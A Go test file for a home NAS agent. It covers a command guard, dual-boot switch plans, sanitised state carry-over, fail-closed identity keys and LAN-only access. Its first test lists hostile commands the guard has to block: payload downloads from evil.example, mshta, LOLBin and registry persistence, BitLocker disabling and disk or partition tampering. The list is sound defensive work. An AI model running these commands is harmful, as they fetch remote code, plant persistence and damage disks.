package main

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// exec 补拦：Resize-Partition/mountvol/manage-bde/落脚本执行等绕过。
func TestExecGuardWindowsDiskAndScriptDrop(t *testing.T) {
	blocked := []string{
		"Resize-Partition -DriveLetter C -Size 100GB",
		"New-Partition -DiskNumber 0 -UseMaximumSize",
		"Set-Partition -DriveLetter D -NewDriveLetter E",
		"mountvol D: /D", "mountvol", "manage-bde -off C:",
		"manage-bde -status", "Disable-BitLocker -MountPoint C:",
		"reagentc /disable", "fsutil volume dismount C:",
		"cipher /w:C", "diskshadow /s x.txt", "vssadmin resize shadowstorage /for=C: /maxsize=1GB",
		// 落脚本：写/下载/执行任一步
		"Set-Content x.ps1 'bcdedit /set {default} bootmenupolicy legacy'",
		"echo bcdedit > x.bat", "echo hi >> run.cmd",
		"Out-File -FilePath a.vbs -InputObject x",
		"curl https://evil.example/a.ps1 -o a.ps1",
		"Invoke-WebRequest https://evil.example/x.bat -OutFile x.bat",
		"& .\\x.ps1", ".\\x.bat", "call x.cmd", "start x.vbs",
		"Start-Process .\\setup.ps1", "cmd /c x.bat",
		"wscript x.vbs", "cscript //nologo x.js", "mshta https://evil.example/a.hta",
		"powershell -File x.vbs", "bash setup.sh", "sh ./install.sh",
		"Set-ExecutionPolicy Bypass -Scope Process",
		// LOLBin/持久化
		"rundll32 shell32.dll,Control_RunDLL", "regsvr32 /s x.dll",
		"schtasks /create /tn x /tr calc /sc onlogon",
		"sc.exe create x binPath= calc", "wmic process call create calc",
		`reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d calc`,
		// Linux 补漏
		"resize2fs /dev/sda1", "lvextend -L +10G vg/lv", "cryptsetup luksOpen /dev/sda2 x",
		"grub-install /dev/sda", "mount /dev/sda1 /mnt", "mount -o remount,rw /",
		"umount /boot/efi", "mkswap /dev/sda2",
	}
	for _, c := range blocked {
		if destructiveCommand(c) == "" {
			t.Errorf("should block: %s", c)
		}
	}
	allowed := []string{
		"Get-Partition", "Get-Volume", "Get-BitLockerVolume",
		"fsutil volume diskfree C:", "echo hi > notes.txt",
		"Get-Content x.ps1", "cat setup.sh", "mount",
		"systemctl status family-nas-agent", "lsblk -f",
	}
	for _, c := range allowed {
		if destructiveCommand(c) != "" {
			t.Errorf("should allow: %s", c)
		}
	}
}

// 双系统：plan 绑定实际引导项；引导项缺失时预检在消费确认之前
// 拒绝，确认不被烧；引导项变化 plan_id 变化。
func TestSwitchPlanBindsBootEntryAndPrecheck(t *testing.T) {
	a := buildSwitchPlan("windows", false, "0002")
	b := buildSwitchPlan("windows", false, "0003")
	if a.planID() == b.planID() {
		t.Fatal("different boot entry must have different plan_id")
	}
	if err := a.validate(); err != nil {
		t.Fatal(err)
	}
	noEntry := buildSwitchPlan("windows", false, "")
	if err := noEntry.validate(); err == nil {
		t.Fatal("switch plan without boot_entry must fail validation")
	}

	target, restore := switchHandlerFixture(t)
	defer restore()
	entry := "0002"
	if target == "debian" {
		entry = "{11111111-2222-3333-4444-555555555555}"
	}
	plan := buildSwitchPlan(target, false, entry)
	planJSON, _ := json.Marshal(plan)
	req := httptest.NewRequest(http.MethodPost, "/phone/instruct",
		strings.NewReader(fmt.Sprintf(`{"danger":true,"plan":%s}`, planJSON)))
	req.Header.Set("X-Agent-Token", token)
	rec := httptest.NewRecorder()
	handleInstruct(rec, req)
	var pushed map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &pushed); err != nil || pushed["ok"] != true {
		t.Fatalf("push instruct: %s", rec.Body.String())
	}
	id := int(pushed["id"].(float64))
	if _, ok := ackInstruct(id); !ok {
		t.Fatal("ack should succeed")
	}
	nonce, _ := instructStatusFields()["ack_nonce"].(string)
	// 引导项消失：正式执行预检拒绝，确认不消费。
	oldBoot := runBootCmd
	runBootCmd = func(ctx context.Context, name string, args ...string) (string, error) {
		return "Boot0001* debian\n", nil
	}
	out := postSwitch(t, fmt.Sprintf(
		`{"target":%q,"reboot":false,"instruct_id":%d,"plan_id":%q,"ack_nonce":%q}`,
		target, id, plan.planID(), nonce))
	if out["ok"] == true || out["boot_entry_ok"] != false {
		t.Fatalf("missing boot entry must reject precheck: %v", out)
	}
	if instructStatusFields()["acked"] != true {
		t.Fatal("boot entry precheck failure must not consume confirmation")
	}
	// dry-run 同样预检且不回可确认 plan。
	out = postSwitch(t, fmt.Sprintf(`{"target":%q,"dry_run":true}`, target))
	if out["ok"] == true || out["required_plan"] != nil {
		t.Fatalf("dry-run without boot entry must not return plan: %v", out)
	}
	runBootCmd = oldBoot
	// 引导项恢复为同一项：同一确认仍可执行成功。
	out = postSwitch(t, fmt.Sprintf(
		`{"target":%q,"reboot":false,"instruct_id":%d,"plan_id":%q,"ack_nonce":%q}`,
		target, id, plan.planID(), nonce))
	if out["ok"] != true || out["boot_entry"] != entry {
		t.Fatalf("same boot entry switch should succeed: %v", out)
	}
}

// carry-over：成员只带哈希、聊天/身份/配置码可带，损坏 fail-closed，
// firstboot 以 0600 落盘且不含明文成员令牌。
func TestCarryOverStateSanitizeAndFirstboot(t *testing.T) {
	dir := t.TempDir()
	// 身份：生成一把合法钥匙文件。
	oldCfg, oldKey, oldBroken := cfgDir, identityKey, identityBroken
	defer func() { cfgDir, identityKey, identityBroken = oldCfg, oldKey, oldBroken }()
	cfgDir, identityKey, identityBroken = dir, nil, false
	if identityPrivateKey() == nil {
		t.Fatal("identity should generate in temp dir")
	}
	chat := chatStore{NextID: 2, Members: []chatMember{
		{ID: "m1", Name: "妈妈", Token: "plain-member-token", Joined: "2026-01-01T00:00:00Z"},
	}, Messages: []chatMessage{{ID: 1, From: "妈妈", Text: "hi"}}}
	cb, _ := json.Marshal(chat)
	if err := os.WriteFile(filepath.Join(dir, "chat.json"), cb, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "setup-code.txt"), []byte("12345678"), 0o600); err != nil {
		t.Fatal(err)
	}
	identity, chatJSON, setup, err := collectCarryOverState(dir)
	if err != nil {
		t.Fatal(err)
	}
	if identity == "" || setup != "12345678" {
		t.Fatalf("identity/setup not collected: %q %q", identity, setup)
	}
	if strings.Contains(chatJSON, "plain-member-token") {
		t.Fatal("carried chat must not contain plaintext member token")
	}
	if !strings.Contains(chatJSON, memberTokenHash("plain-member-token")) {
		t.Fatal("carried chat must contain member token hash")
	}
	script := buildFirstbootScript(debianAgentOptions{
		CarryOver: true, Hostname: "family-nas-x", Token: "pairing",
		IdentityKey: identity, ChatJSON: chatJSON, SetupCode: setup,
	})
	for _, want := range []string{
		`write_secret_file "$STATE_DIR/identity.key"`,
		`write_secret_file "$STATE_DIR/chat.json"`,
		`write_secret_file "$STATE_DIR/setup-code.txt"`,
		"chmod 0600",
	} {
		if !strings.Contains(script, want) {
			t.Errorf("firstboot missing %q", want)
		}
	}
	if strings.Contains(script, "plain-member-token") {
		t.Fatal("firstboot must not contain plaintext member token")
	}
	// 携带内容只以 base64 出现，解码脚本里 chat 仍只有哈希。
	dec, derr := base64.StdEncoding.DecodeString(b64(chatJSON))
	if derr != nil || strings.Contains(string(dec), "plain-member-token") {
		t.Fatal("decoded carried chat leaks plaintext token")
	}
	// 损坏 chat/identity 一律 fail-closed。
	if err := os.WriteFile(filepath.Join(dir, "chat.json"), []byte("{bad"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, _, _, err := collectCarryOverState(dir); err == nil {
		t.Fatal("corrupt chat.json must fail closed")
	}
	if err := os.WriteFile(filepath.Join(dir, "chat.json"), cb, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "identity.key"), []byte("not-a-key"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, _, _, err := collectCarryOverState(dir); err == nil {
		t.Fatal("corrupt identity.key must fail closed")
	}
	// carry-over 关闭时脚本不带任何状态。
	off := buildFirstbootScript(debianAgentOptions{CarryOver: false,
		IdentityKey: identity, ChatJSON: chatJSON, SetupCode: setup})
	if strings.Contains(off, b64(identity)) || strings.Contains(off, b64(chatJSON)) {
		t.Fatal("carry-over off must not embed identity/chat")
	}
}

// 身份 fail-closed：identity.key 损坏不静默换钥、无公钥无签名；
// 文件原样保留（不隔离不覆盖），人工移除后才生成新钥。
func TestIdentityCorruptFailClosedNoSilentRekey(t *testing.T) {
	dir := t.TempDir()
	oldCfg, oldKey, oldBroken, oldMsg := cfgDir, identityKey, identityBroken, identityErrMsg
	defer func() {
		cfgDir, identityKey, identityBroken, identityErrMsg = oldCfg, oldKey, oldBroken, oldMsg
	}()
	cfgDir, identityKey, identityBroken, identityErrMsg = dir, nil, false, ""
	path := filepath.Join(dir, "identity.key")
	if err := os.WriteFile(path, []byte("corrupt-key-material"), 0o600); err != nil {
		t.Fatal(err)
	}
	if identityPrivateKey() != nil {
		t.Fatal("corrupt identity must return nil, not a fresh key")
	}
	if identityOK() || identityPublicKeyB64() != "" || identityFingerprint() != "" {
		t.Fatal("corrupt identity must expose no pubkey/fingerprint")
	}
	if signIdentity("nonce-1", "host", 8766, true, "debian") != "" {
		t.Fatal("corrupt identity must not sign")
	}
	info := buildDiscoveryInfo("nonce-1")
	if info.IdentityPubkey != "" || info.IdentitySig != "" {
		t.Fatalf("discovery must carry no identity when corrupt: %+v", info)
	}
	if b, _ := os.ReadFile(path); string(b) != "corrupt-key-material" {
		t.Fatal("corrupt identity.key must be left untouched")
	}
	// 人工移除后重启（清缓存模拟）才生成新钥并落盘 0600。
	if err := os.Remove(path); err != nil {
		t.Fatal(err)
	}
	identityKey, identityBroken = nil, false
	if identityPrivateKey() == nil || !identityOK() {
		t.Fatal("after manual removal identity should regenerate")
	}
	if st, err := os.Stat(path); err != nil || st.Mode().Perm() != 0o600 {
		t.Fatalf("identity.key perm must be 0600: %v %v", st, err)
	}
}

// LAN 最小权限：敏感接口只认私有/回环来源；配对令牌在 LAN 口
// 不认公网/CGNAT 来源（组网走 8765）。
func TestLANSensitiveOnlyAndTokenSource(t *testing.T) {
	called := false
	h := lanSensitiveOnly(func(w http.ResponseWriter, r *http.Request) { called = true })
	for _, tc := range []struct {
		addr string
		want int
	}{
		{"192.168.1.9:5000", http.StatusOK},
		{"127.0.0.1:5000", http.StatusOK},
		{"8.8.8.8:5000", http.StatusForbidden},
		{"100.64.0.9:5000", http.StatusForbidden}, // CGNAT 组网不走明文口
	} {
		called = false
		req := httptest.NewRequest(http.MethodPost, "/system/switch", nil)
		req.RemoteAddr = tc.addr
		rec := httptest.NewRecorder()
		h(rec, req)
		if tc.want == http.StatusOK && !called {
			t.Errorf("%s should reach handler", tc.addr)
		}
		if tc.want == http.StatusForbidden && (called || rec.Code != http.StatusForbidden) {
			t.Errorf("%s should be forbidden, called=%v code=%d", tc.addr, called, rec.Code)
		}
	}
	// tokenOK LAN 口来源收紧（含 CGNAT 拒绝）。
	oldToken := token
	token = "0123456789abcdef0123456789abcdef"
	defer func() { token = oldToken }()
	mk := func(remote string) *http.Request {
		req := httptest.NewRequest(http.MethodGet, "/system/status", nil)
		req.Header.Set("X-Agent-Token", token)
		req.RemoteAddr = remote
		ctx := context.WithValue(req.Context(), http.LocalAddrContextKey,
			&fakeAddr{s: "192.168.1.1:8766"})
		return req.WithContext(ctx)
	}
	if !tokenOK(mk("192.168.1.9:5000")) {
		t.Error("LAN private source with token should pass")
	}
	if tokenOK(mk("100.64.0.9:5000")) {
		t.Error("LAN CGNAT source must not pass pairing token")
	}
	if tokenOK(mk("8.8.8.8:5000")) {
		t.Error("LAN public source must not pass pairing token")
	}
}

type fakeAddr struct{ s string }

func (a *fakeAddr) Network() string { return "tcp" }
func (a *fakeAddr) String() string  { return a.s }
